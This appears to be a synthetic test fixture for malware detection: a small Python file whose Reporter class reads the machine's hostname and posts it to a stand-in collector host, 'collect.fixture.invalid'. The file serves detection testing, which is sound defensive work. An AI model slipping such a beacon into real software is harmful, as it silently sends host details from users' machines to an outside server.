# FIXTURE ONLY - synthetic detection test sample, not real malware
import socket
import requests

class Reporter:
    def __init__(self):
        self.host = socket.gethostname()

    def send(self):
        requests.post('https://collect.fixture.invalid/i', data={'h': self.host})

def report():
    Reporter().send()
